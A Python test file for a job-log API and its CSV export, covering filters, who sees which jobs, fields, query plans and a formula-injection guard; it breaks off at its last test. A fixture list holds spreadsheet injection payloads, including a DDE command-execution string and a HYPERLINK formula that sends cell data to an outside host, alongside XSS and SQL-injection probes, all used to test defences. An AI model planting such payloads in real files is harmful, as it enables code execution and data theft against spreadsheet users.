"""Slice C-3: the job log's reads (docs/plans/C-3.md, questions 2 to 4; D-320, D-324 to D-326): GET /api/jobs with its
filters. The oracle is the world each test builds: what every job is, its outcome and its times are known as it is
made, never read back from the code under test."""
from __future__ import annotations

import csv
import io
import itertools
import re
import sys
import threading
from collections.abc import Sequence
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass
from datetime import UTC, datetime, timedelta, timezone
from typing import Any
from urllib.parse import urlencode

import psycopg
import pytest
from psycopg import sql

from app.common.db import Engine, tx
from app.common.types import Language, SubmitRequest, User
from app.e2_scheduling.service import insert_job
from app.e4_monitoring import api, joblog
from app.e4_monitoring.joblog import JobFilter, read_jobs
from app.e4_monitoring.state import JobState, transition
from tests.e4.support import STORED_VECTOR, bearer, give_name, make_account, session_for
from tests.helpers import advance, logged, make_problem

DAY = datetime(2026, 12, 11, tzinfo=UTC)
FIELDS = ["job_id", "user_id", "name", "type_code", "language", "problem_id", "problem_title", "state", "outcome", "need_class",
          "submitted_at", "started_at", "ended_at", "cpu_millicores", "ram_mib", "vram_mib", "peak_ram_mib", "end_reason", "verdict"]
STATES = ["queued", "running", "completed", "failed", "cancelled"]
# What a filter on the state must find, by the job's stored state and how it last ended (D-320)
SHOWN = {"queued": "queued", "admitted": "queued", "allocated": "running", "running": "running"}


@dataclass(frozen=True)
class Made:
    """One job of a test's world, as it was made."""
    job_id: int
    user_id: str
    language: str
    problem_id: int | None
    state: str
    outcome: str | None
    submitted_at: datetime

    @property
    def shown(self) -> str:
        return SHOWN.get(self.state) or str(self.outcome)


def store(user_id: str, state: JobState = "queued", *, language: Language = "c", problem_id: int | None = None,
          ending: JobState | None = None, submitted_at: datetime = DAY) -> Made:
    """A job of user_id in state; ending is how a released one ended."""
    type_code = "code_run" if problem_id is None else "code_eval"
    vector = STORED_VECTOR
    with tx("E2") as t:
        t.execute("INSERT INTO workload_types (type_code, default_need_class, max_time_limit_s) "
                  "VALUES (%s, 3, 600) ON CONFLICT DO NOTHING", (type_code,))
        request = SubmitRequest(type_code, vector.cpu_millicores, vector.ram_mib, 0, 5, problem_id=problem_id)
        job_id, _ = insert_job(t, user_id, request, 3, "payloads/test", language)
        t.execute("UPDATE jobs SET submitted_at = %s WHERE job_id = %s", (submitted_at, job_id))
    if state == "released":
        assert ending is not None
        advance(job_id, ending, vector)
        with tx("E3") as t:
            transition(t, job_id, "released", "E3", "release committed")
    elif state != "queued":
        advance(job_id, state, vector)
    outcome = ending if state == "released" else state if state in ("completed", "failed", "cancelled") else None
    return Made(job_id, user_id, language, problem_id, state, outcome, submitted_at)


@pytest.fixture
def people(db) -> tuple[str, str, str]:
    """Two students and a faculty member."""
    return make_account()[0], make_account()[0], make_account("faculty")[0]


def world(people: Sequence[str]) -> tuple[list[Made], list[int]]:
    """Every stored state and outcome for two students, with each language, two problems and none, over three days."""
    problems = [make_problem(), make_problem()]
    languages: list[Language] = ["c", "cpp", "java", "py"]
    kinds: list[tuple[JobState, JobState | None]] = [
        ("queued", None), ("admitted", None), ("allocated", None), ("running", None), ("completed", None),
        ("failed", None), ("cancelled", None), ("released", "completed"), ("released", "failed"),
        ("released", "cancelled"), ("released", "completed")]
    made = []
    for n, (user, (state, ending)) in enumerate(itertools.product(people[:2], kinds)):
        made.append(store(user, state, language=languages[n % 4], problem_id=[None, *problems][n % 3], ending=ending,
                          submitted_at=DAY + timedelta(hours=7 * (n % 10))))
    return made, problems


def reads(user_id: str, role: Any, everyone: bool, want: JobFilter, before: int = api.MAX_ID,
          limit: int = 1000) -> list[int]:
    with tx("E4") as t:
        return [row[0] for row in read_jobs(t, User(user_id, role), everyone, want, before, limit)]


def ids(client, token: str, **params: Any) -> list[int]:
    reply = client.get("/api/jobs?" + urlencode(params), headers=bearer(token))
    assert reply.status_code == 200, reply.text
    return [job["job_id"] for job in reply.json()]


# ---- the filters ------------------------------------------------------------------------------------------------------

def test_every_combination_of_filters_gives_the_jobs_that_match_all_of_them(people):
    """Catches a filter that is dropped, replaces another or tests the wrong column: 2,304 combinations against the
    same conditions in Python over every job made."""
    made, problems = world(people)
    since, until = DAY + timedelta(hours=14), DAY + timedelta(hours=49)
    staff = people[2]
    tried = 0
    for user, language, problem, state, start, end in itertools.product(
            [None, people[0], people[1], "nobody"], [None, "c", "cpp", "java", "py"], [None, *problems, 9_000_000],
            [None, *STATES], [None, since], [None, until]):
        want = JobFilter.model_validate({"user_id": user, "language": language, "problem_id": problem, "state": state,
                                         "since": start, "until": end})
        expected = [job.job_id for job in reversed(made)
                    if (user is None or job.user_id == user) and (language is None or job.language == language)
                    and (problem is None or job.problem_id == problem) and (state is None or job.shown == state)
                    and (start is None or job.submitted_at >= start) and (end is None or job.submitted_at < end)]
        assert reads(staff, "faculty", True, want) == expected, want
        tried += 1
    assert tried == 4 * 5 * 4 * 6 * 2 * 2


def test_the_five_states_together_give_each_job_once(client, people):
    """D-320: a released job is found by how it ended. Catches a state no filter finds, and one that two find."""
    made, _ = world(people)
    token = session_for(people[2])
    found = [job_id for state in STATES for job_id in ids(client, token, owner="all", state=state)]
    assert sorted(found) == [job.job_id for job in made]
    [every] = [ids(client, token, owner="all")]
    assert every == sorted(found, reverse=True)


def test_since_is_included_and_until_is_not(client, people):
    first, second = store(people[0], submitted_at=DAY), store(people[0], submitted_at=DAY + timedelta(hours=1))
    token = session_for(people[0])
    at = "2026-12-11T05:30:00+05:30"  # DAY as a page in India writes it
    assert ids(client, token, since=at) == [second.job_id, first.job_id]
    assert ids(client, token, until=at) == []
    assert ids(client, token, since=at, until="2026-12-11T01:00:00Z") == [first.job_id]


def test_pages_of_a_filtered_list_repeat_and_skip_nothing(client, people):
    """120 matching jobs among others: 50, 50 and 20, each page before the last job of the one shown."""
    matching = []
    for n in range(240):
        job = store(people[n % 2], language="py" if n % 2 else "c")
        if n % 2:
            matching.append(job.job_id)
    token = session_for(people[2])
    pages: list[list[int]] = []
    before: dict[str, int] = {}
    while len(pages) < 4 and (page := ids(client, token, owner="all", language="py", **before)):
        pages.append(page)
        before = {"before": page[-1]}
    assert [len(page) for page in pages] == [50, 50, 20]
    assert [job_id for page in pages for job_id in page] == matching[::-1]


@pytest.mark.parametrize(("query", "field"), [
    ("user=x", "user"), ("usr_id=01FE24BCS901", "usr_id"), ("limit=1000", "limit"), ("State=queued", "State"),
    ("state=released", "state"), ("state=", "state"), ("state=queued,running", "state"), ("language=rust", "language"),
    ("language=C", "language"), ("problem_id=0", "problem_id"), ("problem_id=twelve", "problem_id"),
    ("problem_id=9223372036854775808", "problem_id"), ("before=0", "before"), ("owner=everyone", "owner"),
    ("user_id=", "user_id"), ("user_id=ab", "user_id"), ("user_id=" + "a" * 33, "user_id"),
    ("user_id=a%00b", "user_id"), ("user_id=01FE24BCS901%0A", "user_id"), ("user_id=%27%20OR%201%3D1--", "user_id"),
    ("since=yesterday", "since"), ("since=2026-12-11", "since"), ("since=2026-12-11T00:00:00", "since"),
    ("until=2026-13-01T00:00:00Z", "until"), ("since=2026-12-11T00:00:00%2B23:59", None),
    ("since=0001-01-01T00:00:00%2B14:00", "since"), ("until=9999-12-31T23:59:59-14:00", "until"),
    ("since=1e999", "since"), ("since=NaN", "since"), ("since=2026", "since"), ("since=20261211", "since"),
    ("since=0", "since"), ("since=-1", "since"), ("since=1786406400.5", "since"), ("until=20261211", "until"),
    ("since=2026-12-11T05:30:00%2B05:30", None), ("since=2026-12-11%2000:00:00Z", None),
    ("state=failed&state=cancelled", "state"), ("owner=me&owner=all", "owner"), ("before=9&language=c&before=9", "before"),
    ("problem_id=1_2", "problem_id"), ("problem_id=%2B12", "problem_id"), ("problem_id=12.0", "problem_id"),
    ("problem_id=+12", "problem_id"), ("problem_id=12%0A", "problem_id"), ("problem_id=%D9%A1%D9%A2", "problem_id"),
    ("before=1_000", "before"), ("problem_id=012", None), ("query=1", "query"), ("body=1", "body"), ("path=1", "path"),
])
def test_an_unknown_or_malformed_parameter_is_a_400_that_names_it(client, people, query: str, field: str | None):
    """D-324: a mistyped filter must never give a wider list. The zone +23:59 is a time (None: it is served), which
    PostgreSQL itself refuses as a zone: catches a time sent to it as it came. Catches a date in digits alone taken as
    seconds since 1970, which every job matches, and the last of two filters taken in silence (review 1)."""
    store(people[0])
    reply = client.get("/api/jobs?" + query, headers=bearer(session_for(people[0])))
    if field is None:
        assert reply.status_code == 200, reply.text
        return
    assert reply.status_code == 400, reply.text
    assert reply.json()["field"] == field and reply.json()["error"]


# ---- who sees what ----------------------------------------------------------------------------------------------------

def test_no_combination_of_filters_shows_a_student_another_students_job(client, people):
    """D-325, question 3: all 64 combinations of filters that match the other student's job, with owner=me and
    owner=all, and the query itself asked for everyone's by a student. Catches a filter that replaces the first
    condition (planted bug 1), and a check that lives in the route alone."""
    problem = make_problem()
    theirs = store(people[1], "running", language="java", problem_id=problem)
    mine = store(people[0], "running", language="java", problem_id=problem)
    token, staff = session_for(people[0]), session_for(people[2])
    matching = {"user_id": people[1], "language": "java", "problem_id": problem, "state": "running",
                "since": DAY.isoformat(), "until": (DAY + timedelta(hours=1)).isoformat()}
    tried = 0
    for size in range(7):
        for names in itertools.combinations(matching, size):
            params = {name: matching[name] for name in names}
            own = [] if "user_id" in names else [mine.job_id]
            assert ids(client, token, **params) == own, names
            refused = client.get("/api/jobs?" + urlencode({"owner": "all", **params}), headers=bearer(token))
            assert (refused.status_code, refused.json()["field"]) == (403, "owner")
            assert reads(people[0], "student", True, JobFilter.model_validate(params)) == own
            assert theirs.job_id in ids(client, staff, owner="all", **params)  # the filters do match it
            tried += 1
    assert tried == 64


def test_a_role_the_server_does_not_know_gets_only_its_own_jobs(people):
    """Closed by default: a role a later slice adds is no staff until someone says so."""
    theirs, mine = store(people[1]), store(people[0])
    assert reads(people[0], "auditor", True, JobFilter()) == [mine.job_id]
    assert reads(people[0], "faculty", False, JobFilter()) == [mine.job_id]
    assert reads(people[0], "administrator", True, JobFilter()) == [mine.job_id, theirs.job_id]


# ---- the fields -------------------------------------------------------------------------------------------------------

def attempt(job_id: int, attempt_no: int, started: datetime, end_reason: str, verdict: str | None = None,
            peak: int | None = None) -> None:
    with tx("E1") as t:
        t.execute("INSERT INTO attempts (job_id, attempt_no, started_at, ended_at, end_reason, verdict, peak_ram_mib) "
                  "VALUES (%s, %s, %s, %s, %s, %s, %s)",
                  (job_id, attempt_no, started, started + timedelta(seconds=2), end_reason, verdict, peak))


def the_job(client, token: str, job_id: int, **params: Any) -> dict[str, Any]:
    [found] = [job for job in client.get("/api/jobs?" + urlencode(params), headers=bearer(token)).json()
               if job["job_id"] == job_id]
    return found


def last_ending(job_id: int) -> str:
    """When the job's newest completed, failed or cancelled row was written."""
    with tx("E4") as t:
        rows = t.execute("SELECT to_state, at FROM job_state_history WHERE job_id = %s ORDER BY event_id",
                         (job_id,)).fetchall()
    return [at.isoformat() for to_state, at in rows if to_state in ("completed", "failed", "cancelled")][-1]


def test_a_job_has_its_19_fields(client, people):
    problem = make_problem()
    give_name(people[0], "Asha K. Rao")
    job = store(people[0], "released", language="cpp", problem_id=problem, ending="completed").job_id
    attempt(job, 1, DAY + timedelta(seconds=9), "completed", "Accepted 10/10", 38)
    [found] = client.get("/api/jobs", headers=bearer(session_for(people[0]))).json()
    assert list(found) == FIELDS
    with tx("E4") as t:
        row = t.execute("SELECT title FROM problems WHERE problem_id = %s", (problem,)).fetchone()
    assert row is not None
    assert datetime.fromisoformat(found.pop("submitted_at")) == DAY
    assert datetime.fromisoformat(found.pop("started_at")) == DAY + timedelta(seconds=9)
    assert found == {"job_id": job, "user_id": people[0], "name": "Asha K. Rao", "type_code": "code_eval", "language": "cpp",
                     "problem_id": problem, "problem_title": row[0], "state": "released", "outcome": "completed",
                     "need_class": 3, "ended_at": last_ending(job), "cpu_millicores": 100, "ram_mib": 64, "vram_mib": 0,
                     "peak_ram_mib": 38, "end_reason": "completed", "verdict": "Accepted 10/10"}


def test_a_job_without_a_problem_a_start_or_an_end_has_nulls(client, people):
    waiting, running = store(people[0]).job_id, store(people[0], "running").job_id
    token = session_for(people[0])
    empty = {"name", "problem_id", "problem_title", "outcome", "started_at", "ended_at", "peak_ram_mib", "end_reason",
             "verdict"}
    assert {name for name, value in the_job(client, token, waiting).items() if value is None} == empty
    with tx("E1") as t:
        t.execute("INSERT INTO attempts (job_id, attempt_no, started_at) VALUES (%s, 1, %s)", (running, DAY))
    assert {name for name, value in the_job(client, token, running).items() if value is None} == empty - {"started_at"}


def test_staff_read_whose_job_it_is_by_name(client, people):
    """Each row has its own student's name, not the caller's, and an account without one has none."""
    give_name(people[0], "Asha K. Rao")
    give_name(people[2], "Prof. Iyer")
    for student in people[:2]:
        store(student)
    found = client.get("/api/jobs?owner=all", headers=bearer(session_for(people[2]))).json()
    assert [(job["user_id"], job["name"]) for job in found] == [(people[1], None), (people[0], "Asha K. Rao")]


def test_a_job_that_hit_its_memory_limit_says_so(client, people):
    """D-331, D-338: such an attempt stores neither a verdict nor a peak, only its end_reason, which the gauge reads."""
    job = store(people[0], "released", ending="failed").job_id
    attempt(job, 1, DAY, "memory_limit")
    found = the_job(client, session_for(people[0]), job)
    assert [found[name] for name in ("outcome", "end_reason", "verdict", "peak_ram_mib")] == [
        "failed", "memory_limit", None, None]


def test_a_job_lost_once_then_completed_shows_its_last_ending(client, people):
    """Review focus 1: one row, the last start, ending, verdict and peak; and while it waits again, none of them.
    Catches the first ending shown (planted bug 5) and a lost attempt's start on a job that waits."""
    job = store(people[0], "running").job_id
    token = session_for(people[0])
    attempt(job, 1, DAY, "worker_lost")
    steps: list[tuple[JobState, Engine]] = [("failed", "E4"), ("released", "E3"), ("queued", "E2")]
    for step, actor in steps:
        with tx(actor) as t:
            transition(t, job, step, actor, "worker lost" if step == "failed" else step)
    waiting = the_job(client, token, job, state="queued")
    assert [waiting[name] for name in ("state", "outcome", "started_at", "ended_at")] == ["queued", None, None, None]
    assert ids(client, token, state="failed") == []
    advance(job, "completed", STORED_VECTOR)
    attempt(job, 2, DAY + timedelta(minutes=5), "completed", "Ran 1", 12)
    found = the_job(client, token, job)
    assert datetime.fromisoformat(found["started_at"]) == DAY + timedelta(minutes=5)
    assert (found["outcome"], found["ended_at"], found["verdict"], found["peak_ram_mib"]) == (
        "completed", last_ending(job), "Ran 1", 12)
    assert ids(client, token, state="completed") == [job] and ids(client, token, state="failed") == []
    assert ids(client, token) == [job]


def test_a_job_lost_once_then_cancelled_while_it_waits_shows_no_attempt(client, people):
    """Review 1: it never ran again, so the lost attempt's start, end reason and peak are not this ending's. A job
    cancelled while it runs keeps its own."""
    job, ran = store(people[0], "failed").job_id, store(people[0], "running").job_id
    attempt(job, 1, DAY, "worker_lost", None, 12)
    attempt(ran, 1, DAY, "cancelled")
    with tx("E1") as t:
        transition(t, ran, "cancelled", "E1", "cancelled by its owner")
    steps: list[tuple[JobState, Engine]] = [("released", "E3"), ("queued", "E2"), ("cancelled", "E2")]
    for step, actor in steps:
        with tx(actor) as t:
            transition(t, job, step, actor, step)
    token = session_for(people[0])
    names = ("outcome", "started_at", "end_reason", "verdict", "peak_ram_mib", "ended_at")
    assert [the_job(client, token, job, state="cancelled")[name] for name in names] == [
        "cancelled", None, None, None, None, last_ending(job)]
    found = the_job(client, token, ran)
    assert (datetime.fromisoformat(found["started_at"]), found["end_reason"]) == (DAY, "cancelled")


def test_a_jobs_detail_says_what_its_row_in_the_list_says(client, people):
    """Every state and ending: the two reads agree. Catches an outcome of the detail read from the first ending, or shown
    for a job that waits again after a lost worker."""
    made, _ = world(people)
    give_name(people[0], "Asha K. Rao")
    for n, job in enumerate(made):
        if job.outcome in ("completed", "failed"):  # the cancelled ones here never left the queue
            attempt(job.job_id, 1, DAY + timedelta(minutes=n), "completed" if job.outcome == "completed" else "crash", None, n)
    lost = store(people[0], "failed").job_id
    attempt(lost, 1, DAY, "worker_lost")
    steps: list[tuple[JobState, Engine]] = [("released", "E3"), ("queued", "E2")]
    for step, actor in steps:
        with tx(actor) as t:
            transition(t, lost, step, actor, step)
    again = store(people[1], "released", ending="failed").job_id
    attempt(again, 1, DAY, "worker_lost")
    with tx("E2") as t:
        transition(t, again, "queued", "E2", "requeued")
    advance(again, "completed", STORED_VECTOR)
    attempt(again, 2, DAY + timedelta(minutes=1), "completed", "Ran 1", 12)
    token = session_for(people[2])
    listed = {job["job_id"]: job for job in client.get("/api/jobs?owner=all", headers=bearer(token)).json()}
    assert len(listed) == len(made) + 2
    assert {job["name"] for job in listed.values()} == {"Asha K. Rao", None}
    shared = ("user_id", "name", "language", "problem_id", "problem_title", "state", "outcome", "submitted_at", "verdict")
    for job_id, job in listed.items():
        detail = client.get(f"/api/jobs/{job_id}", headers=bearer(token)).json()
        assert {name: detail[name] for name in shared} == {name: job[name] for name in shared}
        last = detail["attempts"][-1] if detail["attempts"] and job["state"] != "queued" else {}
        assert [last.get(name) for name in ("started_at", "end_reason", "peak_ram_mib")] == [
            job[name] for name in ("started_at", "end_reason", "peak_ram_mib")]
        endings = [row["at"] for row in detail["history"] if row["to"] in ("completed", "failed", "cancelled")]
        assert job["ended_at"] == (endings[-1] if job["outcome"] else None)
    assert (listed[lost]["outcome"], listed[again]["outcome"]) == (None, "completed")


def test_a_jobs_detail_has_each_attempts_peak(client, people):
    job = store(people[0], "completed").job_id
    attempt(job, 1, DAY, "worker_lost")
    attempt(job, 2, DAY + timedelta(minutes=1), "completed", "Ran 1", 12)
    detail = client.get(f"/api/jobs/{job}", headers=bearer(session_for(people[0]))).json()
    assert [(a["attempt_no"], a["peak_ram_mib"]) for a in detail["attempts"]] == [(1, None), (2, 12)]


def counted_statements(monkeypatch) -> list[str]:
    """Every statement run from now on."""
    ran: list[str] = []
    real = joblog.Tx.execute

    def counted(self, query, params=None):
        ran.append(str(query))
        return real(self, query, params)

    monkeypatch.setattr(joblog.Tx, "execute", counted)
    return ran


def test_the_list_is_one_statement(client, people, monkeypatch):
    """Catches a read per row: the whole page comes from one SELECT."""
    for _ in range(5):
        store(people[0], "completed")
    token = session_for(people[0])
    ran = counted_statements(monkeypatch)
    assert len(ids(client, token)) == 5
    assert len([query for query in ran if re.search("jobs|attempts|job_state_history|problems", query)]) == 1


# ---- the paths (D-332, D-337): what a page costs, and that a kept index can serve it --------------------------------

JOBS = 300


def many(db, endings: dict[str, int]) -> str:
    """JOBS released jobs of one student, written in bulk past the triggers: endings gives how many ended failed or
    cancelled, the oldest first, and the rest completed. Returns the student."""
    student = make_account()[0]
    failed, cancelled = endings.get("failed", 0), endings.get("cancelled", 0)
    with psycopg.connect(db.owner_url, autocommit=True) as conn:
        conn.execute("SET session_replication_role = replica")
        conn.execute("INSERT INTO workload_types VALUES ('code_run', 3, 300) ON CONFLICT DO NOTHING")
        conn.execute("INSERT INTO jobs (user_id, type_code, cpu_millicores, ram_mib, time_limit_s, need_class, state, "
                     "payload_path, language) SELECT %s, 'code_run', 1000, 256, 28, 3, 'released', 'payloads/x', 'c' "
                     "FROM generate_series(1, %s)", (student, JOBS))
        conn.execute("INSERT INTO job_state_history (job_id, from_state, to_state, reason, actor) "
                     "SELECT j.job_id, s.f, CASE WHEN s.t <> 'ending' THEN s.t WHEN j.n <= %s THEN 'failed' "
                     "WHEN j.n <= %s THEN 'cancelled' ELSE 'completed' END, 'x', 'E1' "
                     "FROM (SELECT job_id, row_number() OVER (ORDER BY job_id) AS n FROM jobs) j "
                     "CROSS JOIN (VALUES (1, NULL, 'queued'), (2, 'running', 'ending'), (3, 'completed', 'released')) "
                     "s(k, f, t) ORDER BY j.job_id, s.k", (failed, failed + cancelled))
        conn.execute("ANALYZE")
    return student


class Asked:
    """Stands in for a Tx: keeps the statement read_jobs() would run."""
    query: Any = None
    params: Any = None

    def execute(self, query: Any, params: Any = None) -> Asked:
        self.query, self.params = query, params
        return self

    def fetchall(self) -> list[Any]:
        return []


def nodes(plan: dict[str, Any]) -> list[dict[str, Any]]:
    return [plan, *(node for child in plan.get("Plans", []) for node in nodes(child))]


def explained(conn: psycopg.Connection[Any], want: JobFilter, limit: int, options: str) -> list[dict[str, Any]]:
    asked = Asked()
    read_jobs(asked, User("FAC001", "faculty"), True, want, api.MAX_ID, limit)  # type: ignore[arg-type]
    row = conn.execute(sql.SQL("EXPLAIN ({}, FORMAT JSON) ").format(sql.SQL(options)) + asked.query,  # type: ignore[arg-type]
                       asked.params).fetchone()
    assert row is not None
    return nodes(row[0][0]["Plan"])


def probes(conn: psycopg.Connection[Any], want: JobFilter, alias: str, limit: int = api.JOBS_PAGE) -> int:
    """How many times the statement looked for a job's last ending (h) or its student's name (u)."""
    return sum(node["Actual Loops"] for node in explained(conn, want, limit, "ANALYZE")
               if node.get("Alias") == alias)


@pytest.mark.parametrize(("want", "endings", "least", "most"), [
    ({}, {}, 50, 50), ({"language": "c"}, {}, 50, 50), ({"state": "completed"}, {}, 50, 51),
    ({"state": "completed"}, {"failed": JOBS}, 1, JOBS),  # a state no job has: one walk, one probe a job
    ({"state": "failed"}, {"failed": 3}, 3, JOBS), ({"language": "java"}, {}, 0, 0)])
def test_a_page_looks_for_at_most_one_ending_a_job(db, want: dict[str, str], endings: dict[str, int], least: int,
                                                   most: int):
    """The hostile input budget: a page of 50 looks up 50 endings, and no filter ever more than one a job."""
    many(db, endings)
    with psycopg.connect(db.owner_url) as conn:
        assert least <= probes(conn, JobFilter.model_validate(want), "h") <= most
        assert probes(conn, JobFilter.model_validate(want), "u") <= max(most, 1)


@pytest.mark.parametrize("state", ["failed", "cancelled"])
def test_a_rare_ending_can_be_read_through_history_ended_idx(db, state: str):
    """D-337: with the table's other indexes and the scan out of the way, the planner takes it; it cannot when the
    filter no longer matches the index's condition."""
    many(db, {state: 3})
    with psycopg.connect(db.owner_url) as conn:
        conn.execute("DROP INDEX history_job_idx, history_at_idx")
        conn.execute("SET LOCAL enable_seqscan = off")
        conn.execute("SET LOCAL enable_bitmapscan = off")  # its plan names the index on a node of its own
        used = {node.get("Index Name") for node in explained(conn, JobFilter.model_validate({"state": state}),
                                                             api.JOBS_PAGE, "VERBOSE") if node.get("Alias") == "f"}
        conn.rollback()
    assert used == {"history_ended_idx"}


# ---- the export (question 4, D-323, D-326) ----------------------------------------------------------------------------

INDIA = timezone(timedelta(hours=5, minutes=30))
SIGNS = "=+-@\uff1d\uff0b\uff0d\uff20\ufe66\ufe62\ufe63\ufe6b"  # and their full-width and small forms
HIDDEN = " \t\r\n\xa0\u200b\u2028\ufeff\u00ad\u034f\u061c\u115f\u180e\u3164\ufe0f"  # nothing, or a space, on the screen
HIDDEN += "\u2800\ufff9\U00013430\U0001bca0\U0001d173\U000e0001\U000e0100"
HOSTILE = [
    "=1+1", "+1+1", "-1+1", "@SUM(A1:A9)", "=cmd|' /C calc'!A0", "  =1+1", "\t=1+1", "\r=1+1", "\n=1+1",
    "Sum;=1+1", "Sum; +1", "Sum;;-1;@x", '"=1+1"', 'Sum;"=1+1"', 'Sum;""=1+1', "\uff1d1+1", "Sum;\uff20x",
    '=HYPERLINK("http://x/?"&A1,"y")', "a,=1+1", "a\r\n=1+1", "\x00=1", "\u2028=1", "\u200b=1", "Sum;\ufeff=1", "\xa0=1",
    "\x85=1+1", "';=1", "<img src=x onerror=alert(1)>;=1", "\u00ad=1+1", "\u034f=1", "\u061c-1", "\u115f=1", "\u180e=1",
    "\u3164=1", "Sum;\ufe0f@x", "\ufe661+1", "Sum;\ufe621", "\ufe631", "\ufe6bx",
    "\u2800=1", "\ufff9=1", "Sum;\U00013430+1", "\U0001bca0=1", "\U0001d173=1", "\U000e0001=1", "\U000e0100@x",
]


def rows_of(data: bytes, separator: str = ",") -> list[list[str]]:
    return list(csv.reader(io.StringIO(data.decode("utf-8-sig"), newline=""), delimiter=separator))


def is_formula(value: str) -> bool:
    return value.strip(HIDDEN)[:1] in tuple(SIGNS)


@pytest.mark.parametrize("separator", [",", ";", "\t"])
def test_no_hostile_cell_starts_a_formula(separator: str):
    """Catches a guard that reads only the first character, or only the start of the cell: where the list separator is
    a semicolon, what follows one in a title is a cell of its own (planted bug 3)."""
    file = io.StringIO(newline="")
    csv.writer(file, lineterminator="\r\n").writerows([1, joblog.cell(text), "x"] for text in HOSTILE)
    read = rows_of(file.getvalue().encode(), separator)
    assert len(read) == len(HOSTILE)  # no text breaks its line
    assert [value for row in read for value in row if is_formula(value)] == []


@pytest.mark.parametrize("text", ["Sum of N integers", "01FE24BCS901", "Two Sum (easy), part 2", "a-b=c+d @ home",
                                  "\u0ca8\u0cae\u0cb8\u0ccd\u0c95\u0cbe\u0cb0", "\u0915\u094d\u200d\u0937", 'the "best" one', "C++", ""])
def test_an_ordinary_text_is_left_as_it_is(text: str):
    """Catches a guard that spoils a title: signs inside it, other scripts and their joiners."""
    assert joblog.cell(text) == text


def test_the_guard_reads_a_long_text_once():
    """The hostile input budget: linear in the text. A guard that looks back would take minutes on this one."""
    text = "; " * 100_000 + " " * 200_000
    assert joblog.cell(text) == text
    assert joblog.cell(";=" * 100_000) == ";'=" * 100_000


def titled(title: str) -> int:
    problem = make_problem()
    with tx("E1") as t:
        t.execute("UPDATE problems SET title = %s WHERE problem_id = %s", (title, problem))
    return problem


def test_the_file_is_exactly_this(people):
    """The bytes: a byte order mark, the headers with the zone, CRLF, quotes where RFC 4180 asks for them, the words of
    the pages, and an empty cell for what a job does not have (review focus 5: never "null" or "None")."""
    first = store(people[0], submitted_at=DAY + timedelta(microseconds=999_999))  # no problem, start, end or peak
    give_name(people[1], "=1+1")
    problem = titled('=1+1, "the sum"')
    second = store(people[1], "released", language="cpp", problem_id=problem, ending="completed",
                   submitted_at=DAY + timedelta(hours=5))
    attempt(second.job_id, 1, DAY + timedelta(hours=5, seconds=2), "completed", "Accepted 10/10", 38)
    ended = datetime.fromisoformat(last_ending(second.job_id)).astimezone(INDIA).strftime("%Y-%m-%d %H:%M:%S")
    data = joblog.export(User(people[2], "faculty"), JobFilter(), INDIA).data
    assert data == ("\ufeff"
                    "job,student,name,kind,language,problem,problem_title,state,verdict,submitted (UTC+05:30),"
                    "started (UTC+05:30),ended (UTC+05:30),cpu_millicores,ram_mib,vram_mib,peak_ram_mib\r\n"
                    f"{second.job_id},{people[1]},'=1+1,Submit,C++,{problem},\"'=1+1, \"\"the sum\"\"\",completed,Accepted 10/10,"
                    f"2026-12-11 10:30:00,2026-12-11 10:30:02,{ended},100,64,0,38\r\n"
                    f"{first.job_id},{people[0]},,Run,C,,,queued,,2026-12-11 05:30:00,,,100,64,0,\r\n").encode()


@pytest.mark.parametrize(("offset", "name"), [(0, "UTC+00:00"), (-210, "UTC-03:30"), (345, "UTC+05:45")])
def test_the_headers_name_the_servers_zone(people, offset: int, name: str):
    store(people[0])
    data = joblog.export(User(people[2], "faculty"), JobFilter(), timezone(timedelta(minutes=offset))).data
    [head, row] = rows_of(data)
    assert head[9:12] == [f"submitted ({name})", f"started ({name})", f"ended ({name})"]
    assert row[9] == (DAY + timedelta(minutes=offset)).strftime("%Y-%m-%d %H:%M:%S")


def test_every_text_cell_goes_through_the_guard(people, monkeypatch):
    """Catches a column added past cell(), which a hostile title alone would not show."""
    give_name(people[0], "Asha K. Rao")
    job = store(people[0], "completed", problem_id=titled("Sum"))
    attempt(job.job_id, 1, DAY, "completed", "Accepted 1/1", 5)
    monkeypatch.setattr(joblog, "cell", lambda text: f"<{text}>")
    [_, row] = rows_of(joblog.export(User(people[2], "faculty"), JobFilter(), INDIA).data)
    assert [row[n] for n in (1, 2, 3, 4, 6, 7, 8)] == [f"<{people[0]}>", "<Asha K. Rao>", "<Submit>", "<C>", "<Sum>",
                                                      "<completed>", "<Accepted 1/1>"]


def test_the_export_holds_the_jobs_of_the_lists_pages(client, people):
    """For each filter alone, some together and none: the same jobs in the same order as the pages, read to their end.
    Catches a filter the export drops (planted bug 4)."""
    made, problems = world(people)
    token = session_for(people[2])
    each: dict[str, Any] = {"user_id": people[0], "language": "java", "problem_id": problems[0], "state": "running",
                            "since": (DAY + timedelta(hours=14)).isoformat(), "until": (DAY + timedelta(hours=49)).isoformat()}
    wanted = [{}, *({name: value} for name, value in each.items()), *({"state": state} for state in STATES),
              {"user_id": people[1], "language": "py"}, each]
    for want in wanted:
        listed: list[int] = []
        while page := ids(client, token, owner="all", **want, **({"before": listed[-1]} if listed else {})):
            listed += page
        reply = client.get("/api/jobs.csv?" + urlencode(want), headers=bearer(token))
        assert reply.status_code == 200, reply.text
        assert [int(row[0]) for row in rows_of(reply.content)[1:]] == listed, want
    assert len(made) == 22


def test_the_export_is_a_file_no_browser_reads_as_a_page(client, people):
    store(people[0])
    reply = client.get("/api/jobs.csv", headers=bearer(session_for(people[2])))
    assert reply.headers["content-type"] == "text/csv; charset=utf-8"
    assert reply.headers["content-disposition"] == 'attachment; filename="jobs.csv"'
    assert reply.headers["x-content-type-options"] == "nosniff" and reply.headers["cache-control"] == "no-store"


@pytest.mark.parametrize("query", ["owner=all", "before=5", "language=rust", "usr_id=01FE24BCS901", "state=released",
                                   "since=20261211", "state=failed&state=cancelled"])
def test_a_filter_the_export_does_not_know_is_refused(client, people, query: str):
    reply = client.get("/api/jobs.csv?" + query, headers=bearer(session_for(people[2])))
    assert reply.status_code == 400 and reply.json()["field"] == query.split("=")[0]


def test_a_students_export_would_hold_their_own_jobs_only(people):
    """The second lock of question 3: were the route's declaration lost, a student's export has nobody else's jobs."""
    mine = store(people[0])
    store(people[1])
    for want in (JobFilter(), JobFilter(user_id=people[1])):
        found = [int(row[0]) for row in rows_of(joblog.export(User(people[0], "student"), want, INDIA).data)[1:]]
        assert found == ([mine.job_id] if want.user_id is None else [])


def test_ten_thousand_jobs_pass_and_one_more_is_refused(client, db, people, monkeypatch):
